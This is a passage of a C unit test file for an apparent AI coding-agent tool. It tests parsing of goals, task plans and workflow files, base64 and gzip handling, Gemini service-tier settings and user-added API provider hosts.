    CHECK(!goal_parse("\"unclosed", &g, err, sizeof err) && strstr(err, "closing"));
    CHECK(!goal_parse("\"cat score\" -n 0 x", &g, err, sizeof err) && strstr(err, "-n"));
    CHECK(!goal_parse("\"cat score\" -n 11 x", &g, err, sizeof err) && strstr(err, "-n"));
    CHECK(!goal_parse("\"cat score\" -k 1 x", &g, err, sizeof err) && strstr(err, "-k"));
    CHECK(!goal_parse("\"cat score\" -k many x", &g, err, sizeof err) && strstr(err, "number"));
    CHECK(!goal_parse("   ", &g, err, sizeof err) && strstr(err, "metric"));
    CHECK(goal_parse("\"make bench\" -m xai:grok-4.7,deepseek-chat,claude-opus-5 -k 3 faster", &g, err, sizeof err));
    CHECK(g.nmodels == 3 && !strcmp(g.models[0], "xai:grok-4.7") && !strcmp(g.models[1], "deepseek-chat") && !strcmp(g.models[2], "claude-opus-5") && g.cands == 3);
    CHECK_STR(g.task, "faster");
    goal_spec_free(&g);
    CHECK(!goal_parse("\"x\" -m a,,b go", &g, err, sizeof err) && strstr(err, "empty model"));
    CHECK(!goal_parse("\"x\" -m go", &g, err, sizeof err) && strstr(err, "no goal"));   /* -m takes the next word as its list: no goal is left */
    CHECK(!goal_parse("\"x\" -m", &g, err, sizeof err) && strstr(err, "-m needs"));
    CHECK(!goal_parse("\"cat score\"   \n", &g, err, sizeof err) && strstr(err, "no goal"));
    double v;
    CHECK(goal_number("warming up\n1.5 s\n  42.25  \n\n", &v) && v == 42.25);
    CHECK(goal_number("12", &v) && v == 12);
    CHECK(goal_number("-3e2\r\n", &v) && v == -300);
    CHECK(!goal_number("42 ms", &v));          /* a unit after the number is not a score */
    CHECK(!goal_number("42\nno number here", &v));
    CHECK(!goal_number("nan", &v) && !goal_number("inf", &v) && !goal_number("", &v) && !goal_number(NULL, &v));
    CHECK(goal_better(2.0, 1.0, false) && !goal_better(1.0, 1.0, false) && goal_better(0.5, 1.0, true) && !goal_better(2.0, 1.0, true));
    CHECK(goal_verdict("I made it faster.\n\nGOAL: REACHED\n", why, sizeof why) == GOAL_REACHED);
    CHECK(goal_verdict("**GOAL: IMPOSSIBLE** faster than light is not a thing.", why, sizeof why) == GOAL_IMPOSSIBLE);
    CHECK_STR(why, "faster than light is not a thing.");
    CHECK(goal_verdict("GOAL: IMPOSSIBLE: the disk is full\nGOAL: REACHED", why, sizeof why) == GOAL_REACHED && why[0] == 0);   /* the last line wins */
    CHECK(goal_verdict("the goal is not reached yet, GOAL: REACHED mentioned mid-line", why, sizeof why) == GOAL_NONE);
    CHECK(goal_verdict("nothing about it", why, sizeof why) == GOAL_NONE && goal_verdict(NULL, NULL, 0) == GOAL_NONE);
}

static void test_orchestrate(void) {
    orch_task *t = NULL;
    int n = orch_parse_plan("Here is the plan.\n\nTASK 1: add the flag\nEdit src/a.c: add --dry.\nDONE WHEN: make passes\n\n"
                            "## **Task 2:** document it\nTask 2 depends on the flag being there.\n- README.md\n\ntask 7 - run the tests\nmake test\n", &t);
    CHECK(n == 3);
    CHECK_STR(t[0].title, "add the flag"); CHECK_STR(t[0].body, "Edit src/a.c: add --dry.\nDONE WHEN: make passes");
    CHECK_STR(t[1].title, "document it"); CHECK(strstr(t[1].body, "Task 2 depends on the flag") && strstr(t[1].body, "- README.md"));   /* a sentence is not a header, markdown is no obstacle */
    CHECK_STR(t[2].title, "run the tests"); CHECK_STR(t[2].body, "make test");                                                       /* numbered as they come */
    CHECK(t[0].after == 0 && t[1].after == 1u && t[2].after == 2u);   /* a plan that says nothing runs in order */
    orch_tasks_free(t, n);
    n = orch_parse_plan("TASK 1: a\nAFTER: none\ndo a\n\nTASK 2: b\n**AFTER:** none\ndo b\n\nTASK 3: c\nAfter: tasks 1 and 2\ndo c\n\nTASK 4: d\ndo d after lunch\n\nTASK 5: e\nAFTER: 5, 9, 1\ndo e\n", &t);
    CHECK(n == 5 && t[0].after == 0 && t[1].after == 0 && t[2].after == 3u && t[3].after == 4u);   /* none, none, both, and — unsaid — the one before */
    CHECK(t[4].after == 1u);                                             /* itself and a task that is not there do not count */
    CHECK_STR(t[2].body, "do c"); CHECK_STR(t[3].body, "do d after lunch");   /* the line is no part of the instructions; a sentence stays */
    orch_tasks_free(t, n);
    /* LAYER: n (/plan): a task with none takes the layer before it, the first is in layer 1, and a layer never goes back */
    n = orch_parse_plan("TASK 1: pom\nLAYER: 1\ndo pom\n\nTASK 2: entity\n**Layer:** 2\ndo entity\n\nTASK 3: repo\ndo repo\n\n"
                        "TASK 4: service\nLAYER: 3\ndo service\n\nTASK 5: back\nLAYER: 2\ndo back\n\nTASK 6: x\nLAYER: 4\nAFTER: none\ndo x\n", &t);
    CHECK(n == 6 && t[0].layer == 1 && t[1].layer == 2 && t[2].layer == 2 && t[3].layer == 3 && t[4].layer == 3 && t[5].layer == 4);
    CHECK_STR(t[2].body, "do repo"); CHECK(t[5].after == 0);   /* the layer line is no part of the instructions; AFTER still reads */
    orch_tasks_free(t, n);
    n = orch_parse_plan("TASK 1: a\ndo a\n\nTASK 2: b\ndo b\n", &t);
    CHECK(n == 2 && t[0].layer == 1 && t[1].layer == 1);   /* a plan with no layers is one layer */
    orch_tasks_free(t, n);
    n = orch_parse_plan("TASK 1: a\nLAYER: 2\ndo a\n\nTASK 2: b\nLAYER: x\ndo b\n", &t);
    CHECK(n == 2 && t[0].layer == 2 && t[1].layer == 2);   /* a layer that is no number is not one: the layer before it stands */
    orch_tasks_free(t, n);
    n = orch_parse_plan("TASK 1\nJust the instructions.\n\nTASK 2: —\n", &t);
    CHECK(n == 2); CHECK_STR(t[0].title, ""); CHECK_STR(t[0].body, "Just the instructions.");
    orch_tasks_free(t, n);
    /* ROLE: and OWNS: belong to their task, not its instructions; CONTRACT: is the plan's, read before the first task */
    char *contract = NULL;
    n = orch_parse_plan_ex("Plan.\nCONTRACT: package com.x; entity Hours(id, project, hours)\n- Repo: HoursRepo with findByWeek\n\n"
                           "TASK 1: entities\nROLE: entity\nOWNS: src/main/java/com/x/model/, src/test/java/com/x/model\ndo the entities\n\n"
                           "TASK 2: service\nROLE: service\nOWNS: `src/main/java/com/x/service/HoursService.java`\nAFTER: 1\ndo the service\n\n"
                           "TASK 3: plain\nROLE:\ndo it\n", &t, &contract);
    CHECK(n == 3 && contract && strstr(contract, "entity Hours") && strstr(contract, "Repo: HoursRepo") && !strstr(contract, "TASK 1"));
    CHECK_STR(t[0].role, "entity"); CHECK(t[0].nowns == 2 && !strcmp(t[0].owns[0], "src/main/java/com/x/model/") && !strcmp(t[0].owns[1], "src/test/java/com/x/model"));
    CHECK_STR(t[1].role, "service"); CHECK(t[1].nowns == 1 && !strcmp(t[1].owns[0], "src/main/java/com/x/service/HoursService.java"));
    CHECK(t[1].after == 1u && t[2].after == 2u && t[2].role == NULL && t[2].nowns == 0);   /* an empty ROLE: is no role */
    CHECK_STR(t[1].body, "do the service");
    free(contract); orch_tasks_free(t, n);
    n = orch_parse_plan_ex("TASK 1: a\ndo a\n", &t, &contract);
    CHECK(n == 1 && contract == NULL && t[0].role == NULL && t[0].owns == NULL);   /* a plan without the new lines parses as before */
    orch_tasks_free(t, n);
    /* OWNS: paths clash when they name one file, or a directory and what is in it; a prefix that is no directory does not */
    CHECK(!owns_overlap_one("src/a", "src/ab") && !owns_overlap_one("pom.xml", "src/pom.xml"));
    CHECK(owns_overlap_one("src/a", "src/a") && owns_overlap_one("src/main/java/x/", "src/main/java/x/service/S.java"));
    CHECK(owns_overlap_one("./src/", "src/x") && owns_overlap_one("pom.xml/", "pom.xml"));
    CHECK(owns_overlap_one(".", "anything/at/all") && owns_overlap_one("", "x"));   /* the whole project clashes with all */
    char *la[] = { "x/a.java", "pom.xml" }, *lb[] = { "pom.xml" }, *lc[] = { "y/" };
    CHECK(owns_overlap(la, 2, lb, 1) && !owns_overlap(la, 2, lc, 1) && !owns_overlap(la, 2, NULL, 0));
    CHECK(orch_parse_plan("I would rather talk first.\nThe task is unclear.", &t) == 0 && t == NULL);
    CHECK(orch_parse_plan("", &t) == 0 && orch_parse_plan(NULL, &t) == 0);
    sbuf many; sb_init(&many);
    for (int i = 1; i <= ORCH_MAX_TASKS + 3; i++) sb_printf(&many, "TASK %d: step %d\ndo %d\n", i, i, i);
    n = orch_parse_plan(many.data, &t);
    char last[32]; snprintf(last, sizeof last, "do %d", ORCH_MAX_TASKS);
    CHECK(n == ORCH_MAX_TASKS); CHECK_STR(t[n - 1].body, last);   /* no more than that, and the last one kept whole */
    orch_tasks_free(t, n); sb_free(&many);
    n = orch_parse_plan("TASK 1: a\ndo a\n", &t);
    CHECK(n == 1 && t[0].kind == ORCH_KIND_TASK);   /* a task of the plan is the ordinary kind */
    orch_tasks_free(t, n);
}

/* the workflow file: slots, aliases, "default", "on MODEL", "none", what it does not understand */
static void test_workflow(void) {
    workflow wf;
    int n = workflow_parse("# Our team\nowner: product-owner on anthropic:claude-opus-5\ncoder: default\n- **QA**: qa-bot\n"
                           "ux: default on openai:gpt-5.2\ncode-reviewer: reviewer\ntests: none\nproduct-review: -\nbanana: x\nshape: y\n", &wf);
    CHECK(n == 5);
    CHECK(wf.slot[WF_OWNER].set && !strcmp(wf.slot[WF_OWNER].skill, "product-owner") && !strcmp(wf.slot[WF_OWNER].model, "anthropic:claude-opus-5"));
    CHECK(wf.slot[WF_CODER].set && wf.slot[WF_CODER].skill == NULL && wf.slot[WF_CODER].model == NULL);   /* default: the built-in instructions */
    CHECK(wf.slot[WF_QA].set && !strcmp(wf.slot[WF_QA].skill, "qa-bot"));                                 /* markdown around the line is fine */
    CHECK(wf.slot[WF_UX_REVIEW].set && wf.slot[WF_UX_REVIEW].skill == NULL && !strcmp(wf.slot[WF_UX_REVIEW].model, "openai:gpt-5.2"));
    CHECK(wf.slot[WF_CODE_REVIEW].set && !strcmp(wf.slot[WF_CODE_REVIEW].skill, "reviewer"));
    CHECK(!wf.slot[WF_TESTS].set && !wf.slot[WF_PRODUCT_REVIEW].set);                                    /* none and - skip a slot */
    CHECK_STR(wf.unknown, "banana, shape");
    workflow_free(&wf);
    /* a later line wins, a skip after a set is a skip; frontmatter and a name are not slots; nothing at all is nothing */
    n = workflow_parse("---\nname: team\ndescription: x\n---\nqa: a\nqa: b\ncoder: x\ncoder: none\n", &wf);
    CHECK(n == 1 && !strcmp(wf.slot[WF_QA].skill, "b") && !wf.slot[WF_CODER].set && wf.unknown[0] == 0);
    workflow_free(&wf);
    {   /* more unknown names than the list holds: it stops at a whole name, is always terminated, and never runs past its buffer */
        sbuf many; sb_init(&many);
        for (int i = 0; i < 60; i++) sb_printf(&many, "bogus-slot-%02d: x\n", i);
        sb_puts(&many, "qa: default\n");
        n = workflow_parse(many.data, &wf);
        size_t ul = strlen(wf.unknown);
        CHECK(n == 1 && wf.slot[WF_QA].set && ul > 0 && ul < sizeof wf.unknown);
        CHECK(!strncmp(wf.unknown, "bogus-slot-00, bogus-slot-01", 28) && strstr(wf.unknown, "bogus-slot-0") != NULL);
        CHECK(wf.unknown[ul - 1] != ',' && wf.unknown[ul - 1] != ' ' && !strstr(wf.unknown, "bogus-slot-59"));
        workflow_free(&wf); sb_free(&many);
    }
    CHECK(workflow_parse("", &wf) == 0 && workflow_parse(NULL, &wf) == 0);
    CHECK_STR(workflow_slot_name(WF_UX_REVIEW), "ux-review");
    /* the file is found by name, project before user; a path is not a name */
    char dir[] = "/tmp/corbie_wf_XXXXXX", old[1024];
    CHECK(mkdtemp(dir) != NULL && getcwd(old, sizeof old) != NULL && chdir(dir) == 0);
    char *h = getenv("HOME"), *oldhome = h ? xstrdup(h) : NULL;
    setenv("HOME", dir, 1);
    CHECK(workflow_find(NULL) == NULL && workflow_find("x") == NULL);
    CHECK(mkdir(".agents", 0755) == 0 && mkdir(".agents/workflows", 0755) == 0);
    CHECK(write_whole_file(".agents/workflow.md", "qa: default\n", 12) == 0 && write_whole_file(".agents/workflows/fast.md", "qa: none\n", 10) == 0);
    char *f = workflow_find(NULL); CHECK(f && !strcmp(f, ".agents/workflow.md")); free(f);
    f = workflow_find("fast"); CHECK(f && !strcmp(f, ".agents/workflows/fast.md")); free(f);
    CHECK(workflow_find("../x") == NULL && workflow_find("a/b") == NULL && workflow_find(".hidden") == NULL);
    if (oldhome) setenv("HOME", oldhome, 1); else unsetenv("HOME");
    free(oldhome);
    CHECK(chdir(old) == 0);
    char cmd[200]; snprintf(cmd, sizeof cmd, "rm -rf %s", dir); CHECK(system(cmd) == 0);
    /* the QA worker's verdict: the last VERDICT line of its report */
    char why[100];
    CHECK(qa_verdict("ran it\nVERDICT: PASS\n", why, sizeof why) == 1 && !why[0]);
    CHECK(qa_verdict("Rule: end with VERDICT: PASS or VERDICT: FAIL\nVERDICT: FAIL the login test crashes\n", why, sizeof why) == 0);
    CHECK_STR(why, "the login test crashes");
    CHECK(qa_verdict("**VERDICT:** FAIL - no tests ran", why, sizeof why) == 0 && !strcmp(why, "no tests ran"));
    CHECK(qa_verdict("VERDICT: FAIL x\nfixed it\nVERDICT: PASS", why, sizeof why) == 1);
    CHECK(qa_verdict("looks fine to me", why, sizeof why) == -1 && qa_verdict(NULL, NULL, 0) == -1);
    /* the example workflows of DOCUMENTATION.md parse as the document says (skipped when run away from the checkout) */
    size_t en; char *ex = read_whole_file("docs/examples/orchestrate/simple/workflow.md", &en, 8192);
    if (ex) {
        CHECK(workflow_parse(ex, &wf) == 4 && wf.unknown[0] == 0 && !wf.slot[WF_TESTS].set && !wf.slot[WF_UX_REVIEW].set);
        CHECK(wf.slot[WF_QA].set && wf.slot[WF_QA].skill == NULL && !strcmp(wf.slot[WF_QA].model, "anthropic:claude-haiku-5") && wf.slot[WF_CODE_REVIEW].model == NULL);
        workflow_free(&wf); free(ex);
    }
    ex = read_whole_file("docs/examples/orchestrate/advanced/workflow.md", &en, 8192);
    if (ex) {
        CHECK(workflow_parse(ex, &wf) == WF_SLOTS && wf.unknown[0] == 0);
        CHECK(!strcmp(wf.slot[WF_OWNER].model, "anthropic:claude-opus-5-5") && wf.slot[WF_CODER].skill == NULL && !strcmp(wf.slot[WF_TESTS].skill, "wf-tests") && wf.slot[WF_TESTS].model == NULL);
        CHECK(!strcmp(wf.slot[WF_CODE_REVIEW].skill, "wf-code-review") && !strcmp(wf.slot[WF_CODE_REVIEW].model, "anthropic:claude-opus-5-5") && !strcmp(wf.slot[WF_UX_REVIEW].skill, "wf-ux-review"));
        /* every skill it names is shipped, with the model: line the table says */
        static const struct { const char *skill, *model; } SK[] = { { "wf-tests", "anthropic:claude-haiku-5" }, { "wf-qa", "anthropic:claude-haiku-5" }, { "wf-code-review", NULL },
                                                                    { "wf-product-review", "anthropic:claude-haiku-5" }, { "wf-ux-review", "anthropic:claude-sonnet-5-5" } };
        for (size_t k = 0; k < sizeof SK / sizeof *SK; k++) {
            char path[200], want[80]; snprintf(path, sizeof path, "docs/examples/orchestrate/advanced/skills/%s/SKILL.md", SK[k].skill);
            size_t sn; char *sd = read_whole_file(path, &sn, 8192);
            snprintf(want, sizeof want, "\nmodel: %s\n", SK[k].model ? SK[k].model : "");
            CHECK(sd && strstr(sd, "\nname: ") && (SK[k].model ? strstr(sd, want) != NULL : strstr(sd, "\nmodel:") == NULL));
            free(sd);
        }
        workflow_free(&wf); free(ex);
    }
}

/* base64 (RFC 4648 test vectors, and bytes that are not text) */
static void test_base64(void) {
    char *a = base64_encode("", 0);   CHECK_STR(a, ""); free(a);
    a = base64_encode("f", 1);        CHECK_STR(a, "Zg=="); free(a);
    a = base64_encode("fo", 2);       CHECK_STR(a, "Zm8="); free(a);
    a = base64_encode("foo", 3);      CHECK_STR(a, "Zm9v"); free(a);
    a = base64_encode("foobar", 6);   CHECK_STR(a, "Zm9vYmFy"); free(a);
    a = base64_encode("\0\xff\xfe", 3); CHECK_STR(a, "AP/+"); free(a);   /* a NUL and high bytes survive */
    a = base64_encode("a\0", 2);     CHECK_STR(a, "YQA="); free(a);
}

#ifdef WITH_ZLIB
#include <zlib.h>
/* the gzip of a body is a gzip stream (RFC 1952: the magic, deflate) that inflates back to the same bytes */
static void test_gzip_round_trip(void) {
    const char *plain = "{\"model\":\"x\",\"messages\":[{\"role\":\"user\",\"content\":\"hi\"}]}";
    size_t n = strlen(plain), zn = 0;
    char *z = gzip_body(plain, n, &zn);
    CHECK(z && zn > 10 && (unsigned char)z[0] == 0x1f && (unsigned char)z[1] == 0x8b && z[2] == 8);
    /* a body that is all NULs and high bytes: the length is what travels, not a string */
    char raw[300]; for (int i = 0; i < 300; i++) raw[i] = (char)(i % 7 == 0 ? 0 : (i * 37) & 0xff);
    size_t zr = 0; char *zrz = gzip_body(raw, sizeof raw, &zr);
    CHECK(zrz && zr > 0);
    z_stream d; memset(&d, 0, sizeof d);
    CHECK(inflateInit2(&d, 15 + 16) == Z_OK);
    unsigned char back[400]; d.next_in = (Bytef *)zrz; d.avail_in = (uInt)zr; d.next_out = back; d.avail_out = sizeof back;
    CHECK(inflate(&d, Z_FINISH) == Z_STREAM_END && d.total_out == sizeof raw && !memcmp(back, raw, sizeof raw));
    inflateEnd(&d);
    free(zrz);
    if (z) {
        z_stream e; memset(&e, 0, sizeof e);
        CHECK(inflateInit2(&e, 15 + 16) == Z_OK);
        unsigned char out[200]; e.next_in = (Bytef *)z; e.avail_in = (uInt)zn; e.next_out = out; e.avail_out = sizeof out;
        CHECK(inflate(&e, Z_FINISH) == Z_STREAM_END && e.total_out == n && !memcmp(out, plain, n));
        inflateEnd(&e);
    }
    free(z);
    CHECK(gzip_available());
}
#else
static void test_gzip_round_trip(void) { CHECK(!gzip_available()); CHECK(gzip_body("x", 1, &(size_t){0}) == NULL); }
#endif

/* which answers mean the server cannot take a gzipped body, and what the probe concludes from two answers */
static void test_gzip_judge(void) {
    CHECK(gzip_refused(415, NULL));
    CHECK(gzip_refused(400, "{\"error\":{\"message\":\"Unsupported Content-Encoding: gzip\"}}"));
    CHECK(gzip_refused(400, "The request body is not valid JSON"));
    CHECK(!gzip_refused(400, "model: claude-x was not found"));          /* a plain 400: not about the encoding */
    CHECK(!gzip_refused(400, "max_tokens is too large"));
    CHECK(!gzip_refused(500, "Content-Encoding: gzip"));                  /* a server error is not a refusal */
    CHECK(!gzip_refused(200, NULL) && !gzip_refused(401, "invalid api key"));
    CHECK(gzip_probe_verdict(200, 200, "{}") == 1);                        /* both fine: gzip works */
    CHECK(gzip_probe_verdict(200, 415, "") == 0);                          /* refused: off */
    CHECK(gzip_probe_verdict(200, 400, "unsupported encoding") == 0);
    CHECK(gzip_probe_verdict(200, 500, "") == -1);                         /* the gzipped call failed another way: no conclusion */
    CHECK(gzip_probe_verdict(401, 200, "") == -1);                         /* the plain call failed: nothing to compare with */
    CHECK(gzip_probe_verdict(401, 415, "") == -1);
}

/* the saved setting: round trip through the config's own lines, and a re-set replaces the entry */
static void test_gzip_setting(void) {
    bool on = true;
    CHECK(!gzip_get("zz-unset", &on));
    gzip_set("zz-host", true);
    CHECK(gzip_get("zz-host", &on) && on);
    gzip_set("zz-host", false);
    CHECK(gzip_get("zz-host", &on) && !on);
    CHECK(g_cfg.n_gzips >= 1);
    int count = 0; for (int i = 0; i < g_cfg.n_gzips; i++) if (!strcmp(g_cfg.gzips[i].name, "zz-host")) count++;
    CHECK(count == 1);   /* one entry per provider */
}

/* Gemini's service tier: Flex is the default of google, standard turns it off, the others never get the field; a refused model drops it */
static void test_service_tier(void) {
    const provider_def *gp = provider_find("google:gemini-4-neon", NULL), *op = provider_find("openai:gpt-5.2", NULL);
    CHECK(service_tier_ok("flex") && service_tier_ok("standard") && service_tier_ok("priority"));
    CHECK(!service_tier_ok("default") && !service_tier_ok("Flex") && !service_tier_ok("") && !service_tier_ok(NULL));
    CHECK(service_tier_saved("google") == NULL);
    CHECK_STR(provider_service_tier(gp, "gemini-4-neon"), "flex");   /* nothing saved: the default */
    CHECK(provider_service_tier(op, "gpt-5.2") == NULL && provider_service_tier(NULL, "x") == NULL);

    model_info mi; provider_parse_model("google:gemini-4-neon", NULL, &mi);
    provider_request in = { .system = "s", .user = "u", .max_tokens = 100 };
    char *body = provider_request_body("google:gemini-4-neon", &mi, &in);
    cJSON *j = cJSON_Parse(body);
    CHECK_STR(cJSON_GetObjectItemCaseSensitive(j, "service_tier")->valuestring, "flex");
    CHECK(provider_body_flex(body));
    char *plain = provider_without_tier(body);
    CHECK(plain && !provider_body_flex(plain) && !strstr(plain, "service_tier") && strstr(plain, "\"model\":\"gemini-4-neon\""));
    char *prio = provider_with_tier(body, "priority");
    CHECK(prio && !provider_body_flex(prio) && strstr(prio, "\"service_tier\":\"priority\""));
    free(prio); free(plain); cJSON_Delete(j); free(body);
    body = provider_request_body("openai:gpt-5.2", &mi, &in);
    CHECK(!strstr(body, "service_tier")); free(body);
    body = provider_request_body("anthropic:claude-opus-5", &mi, &in);
    CHECK(!strstr(body, "service_tier")); free(body);

    cJSON *msgs = cJSON_Parse("[{\"role\":\"user\",\"content\":\"hi\"}]");   /* a turn of the working model carries it too */
    body = provider_turn_body("google:gemini-4-neon", &mi, msgs, NULL, 64000, NULL, false, -1, true);
    CHECK(provider_body_flex(body)); free(body);

    service_tier_set("google", "standard");   /* the config says standard: the field is left out */
    CHECK_STR(service_tier_saved("google"), "standard");
    CHECK(provider_service_tier(gp, "gemini-4-neon") == NULL);
    body = provider_request_body("google:gemini-4-neon", &mi, &in);
    CHECK(!strstr(body, "service_tier")); free(body);
    body = provider_turn_body("google:gemini-4-neon", &mi, msgs, NULL, 64000, NULL, false, -1, true);
    CHECK(!strstr(body, "service_tier")); free(body);
    service_tier_set("google", "priority");
    CHECK_STR(provider_service_tier(gp, "gemini-4-neon"), "priority");
    body = provider_request_body("google:gemini-4-neon", &mi, &in);
    CHECK(strstr(body, "\"service_tier\":\"priority\"") && !provider_body_flex(body)); free(body);
    service_tier_set("google", "bogus");      /* not a tier: kept as it was */
    CHECK_STR(service_tier_saved("google"), "priority");
    service_tier_set("google", NULL);         /* forgotten: the default again */
    CHECK(service_tier_saved("google") == NULL && g_cfg.n_tiers == 0);
    CHECK_STR(provider_service_tier(gp, "gemini-4-neon"), "flex");

    CHECK(provider_flex_refuse(gp, "gemini-zz-flexless", true));   /* a model that answered 400 about the tier: standard, this session */
    CHECK(!provider_flex_refuse(gp, "gemini-zz-flexless", true));  /* said once, and not a second time */
    CHECK(provider_service_tier(gp, "gemini-zz-flexless") == NULL);
    CHECK_STR(provider_service_tier(gp, "gemini-4-neon"), "flex");   /* the others are not touched */
    CHECK(!provider_flex_refuse(op, "gpt-5.2", true));
    for (int i = 0; i < 40; i++) {   /* more refusals than the table holds: each is remembered when it is made, so a resend is not refused again */
        char m[40]; snprintf(m, sizeof m, "gemini-zz-many-%d", i);
        CHECK(provider_flex_refuse(gp, m, true) && provider_service_tier(gp, m) == NULL && !provider_flex_refuse(gp, m, true));
    }
    cJSON_Delete(msgs);

    /* the price: Flex is half of the list price; a price the user set is not halved */
    int k = 0;
    CHECK(usage_cost_usd("google:gemini-4-neon", 1000000, 0, 0, 0, &k) == 1.5 && k == 1);
    CHECK(provider_cost_factor("openai:gpt-5.2") == 1 && provider_cost_factor("gemma3:27b") == 1 && provider_cost_factor(NULL) == 1);
    service_tier_set("google", "standard");
    CHECK(usage_cost_usd("google:gemini-4-neon", 1000000, 0, 0, 0, &k) == 3);
    service_tier_set("google", NULL);
    price_set("google:gemini-4-neon", 3, 15);
    CHECK(usage_cost_usd("google:gemini-4-neon", 1000000, 0, 0, 0, &k) == 3 && k == 2);
    price_set("google:gemini-4-neon", -1, 0);

    /* Flex is sheddable: 503 and 429 are capacity, waited out for FLEX_TRIES (20) calls at most, 30 s apart */
    CHECK(FLEX_TRIES == 20 && FLEX_RETRY_S == 30);
    CHECK(flex_retry_status(503) && flex_retry_status(429) && !flex_retry_status(500) && !flex_retry_status(400) && !flex_retry_status(200));
    CHECK(retry_delay_s(0) == 0 && retry_delay_s(1) == 30 && retry_delay_s(19) == 30);
    CHECK(retry_delay_s(FLEX_TRIES) == 0 && retry_delay_s(FLEX_TRIES + 3) == 0 && retry_delay_s(-1) == 0);
    CHECK(flex_refused(400, "{\"error\":{\"message\":\"service_tier flex is not supported for this model\"}}"));
    CHECK(flex_refused(400, "Unsupported value: Flex tier"));
    CHECK(!flex_refused(400, "Unsupported value: Flex"));       /* "flex" alone could be the request echoed back */
    CHECK(!flex_refused(400, "max tokens are not taken here") && !flex_refused(503, "service_tier") && !flex_refused(400, NULL));

    /* statusline shows the active Google tier after the model name, and nothing for non-Google models */
    char *saved_model = g_cfg.model;
    model_info saved_mi = g_model_info;
    memset(&g_model_info, 0, sizeof g_model_info);
    provider_tier_reset();
    service_tier_set("google", NULL);
    g_cfg.model = "google:gemini-4-hydrogen";
    sbuf st; sb_init(&st); term_status_text(&st, 300);
    CHECK(st.data && strstr(st.data, "gemini-4-hydrogen flex")); sb_free(&st);
    service_tier_set("google", "standard");
    sb_init(&st); term_status_text(&st, 300);
    CHECK(st.data && strstr(st.data, "gemini-4-hydrogen standard")); sb_free(&st);
    service_tier_set("google", "priority");
    sb_init(&st); term_status_text(&st, 300);
    CHECK(st.data && strstr(st.data, "gemini-4-hydrogen priority")); sb_free(&st);
    CHECK(provider_flex_refuse(gp, "gemini-4-hydrogen", true));
    sb_init(&st); term_status_text(&st, 300);
    CHECK(st.data && strstr(st.data, "gemini-4-hydrogen standard")); sb_free(&st);
    provider_tier_reset();
    service_tier_set("google", NULL);
    sb_init(&st); term_status_text(&st, 300);
    CHECK(st.data && strstr(st.data, "gemini-4-hydrogen flex")); sb_free(&st);
    g_cfg.model = "anthropic:claude-opus-5";
    sb_init(&st); term_status_text(&st, 300);
    CHECK(st.data && strstr(st.data, "claude-opus-5") && !strstr(st.data, "claude-opus-5 flex") && !strstr(st.data, "claude-opus-5 standard")); sb_free(&st);
    g_cfg.model = saved_model;
    g_model_info = saved_mi;
}

/* the hosts a user adds (/model add): the rules, the lookup by prefix, replacing and removing */
static void test_hosts(void) {
    char err[200] = "";
    int nb = 0; while (provider_at(nb) && !provider_at(nb)->host) nb++;   /* the built-in table, before any host */
    CHECK(nb == 6);
    CHECK(provider_name_ok("openrouter", err, sizeof err) && provider_name_ok("my-host2", err, sizeof err));
    CHECK(!provider_name_ok("a", err, sizeof err) && !provider_name_ok("Upper", err, sizeof err) && !provider_name_ok("1abc", err, sizeof err) && !provider_name_ok("my_host", err, sizeof err));
    CHECK(!provider_name_ok("xai", err, sizeof err) && !provider_name_ok("grok", err, sizeof err) && !provider_name_ok("claude", err, sizeof err) && !provider_name_ok("moonshot", err, sizeof err));
    CHECK(!provider_name_ok("abcdefghijklmnopqrstuvwxy", err, sizeof err));   /* 25 characters */
    CHECK(!provider_name_ok("grok", err, sizeof err) && strstr(err, "built-in provider's name"));
    CHECK(provider_host_url_ok("https://openrouter.ai/api/v1", err, sizeof err) && provider_host_url_ok("http://127.0.0.1:8080/v1", err, sizeof err) && provider_host_url_ok("http://localhost:1234/v1", err, sizeof err));
    CHECK(!provider_host_url_ok("http://example.com/v1", err, sizeof err) && strstr(err, "plain http"));
    CHECK(!provider_host_url_ok("example.com/v1", err, sizeof err) && !provider_host_url_ok("https://", err, sizeof err) && !provider_host_url_ok("https://a b.com", err, sizeof err) && !provider_host_url_ok("", err, sizeof err));

    int before = provider_host_count();
    CHECK(provider_host_add("openrouter", "https://openrouter.ai/api/v1", NULL, err, sizeof err) == 0);
    const char *model = NULL;
    const provider_def *p = provider_find("openrouter:openai/gpt-5.2", &model);
    CHECK(p && p->host && p->style == PROVIDER_CHAT_COMPLETIONS && !p->example && !p->known_as && p->label);
    CHECK_STR(model, "openai/gpt-5.2");
    CHECK_STR(p->key_env, "OPENROUTER_API_KEY");
    CHECK_STR(provider_base_url(p), "https://openrouter.ai/api/v1");
    CHECK(provider_host_count() == before + 1 && provider_at(nb + before) && !strcmp(provider_at(nb + before)->name, "openrouter"));
    p = provider_find("OpenRouter:x", &model); CHECK(p && p->host);   /* the prefix is matched as the built-ins' are */
    p = provider_find("openrouter:meta-llama/llama-3.3-70b-instruct:free", &model);
    CHECK_STR(model, "meta-llama/llama-3.3-70b-instruct:free");   /* split at the first colon */
    CHECK(provider_host_add("my-host", "http://127.0.0.1:9/v1", NULL, err, sizeof err) == 0);
    p = provider_find("my-host:x", NULL); CHECK(p && !strcmp(p->key_env, "MY_HOST_API_KEY"));   /* NAME_API_KEY */
    CHECK(provider_host_add("bad-key", "https://x.example/v1", "1BAD", err, sizeof err) == -1 && !provider_find("bad-key:x", NULL));
    CHECK(provider_host_add("xai", "https://x.example/v1", NULL, err, sizeof err) == -1);   /* a built-in's name */
    CHECK(provider_host_add("plain", "http://example.com/v1", NULL, err, sizeof err) == -1 && strstr(err, "plain http"));
    CHECK(provider_host_add("openrouter", "https://proxy.example/v1", "OR_KEY", err, sizeof err) == 0);   /* the same name replaces */
    CHECK_STR(provider_base_url(provider_find("openrouter:x", NULL)), "https://proxy.example/v1");
    CHECK_STR(provider_find("openrouter:x", NULL)->key_env, "OR_KEY");
    CHECK(provider_host_count() == before + 2);
    CHECK(provider_find("xai:grok-4.7", NULL) != NULL && provider_find("xai:grok-4.7", NULL)->host == false);
    CHECK(provider_host_remove("my-host") && !provider_find("my-host:x", NULL));
    CHECK(!provider_host_remove("my-host"));
    CHECK(provider_host_remove("openrouter"));
    CHECK(provider_host_count() == before && provider_at(nb + before) == NULL && !provider_find("openrouter:x", NULL));
}

static void test_provider(void) {
    const char *model = NULL;
    const provider_def *p = provider_find("xai:grok-4.7", &model);
    CHECK(p && !strcmp(p->name, "xai") && p->style == PROVIDER_CHAT_COMPLETIONS); CHECK_STR(model, "grok-4.7");
